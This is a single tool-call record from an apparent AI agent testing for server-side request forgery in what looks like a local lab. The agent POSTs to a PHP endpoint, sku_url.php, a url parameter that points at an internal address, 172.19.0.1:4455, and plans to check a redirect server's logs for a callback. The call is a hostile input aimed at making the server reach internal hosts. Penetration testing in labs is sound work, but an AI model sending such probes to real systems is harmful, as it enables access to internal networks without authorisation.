# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察重定向服务器日志与 sku_process 是否被 302 触达；无新信息即收口","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"url=http://172.19.0.1:4455/","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"identifier":"ssrf_redirect_chain_probe"}
```

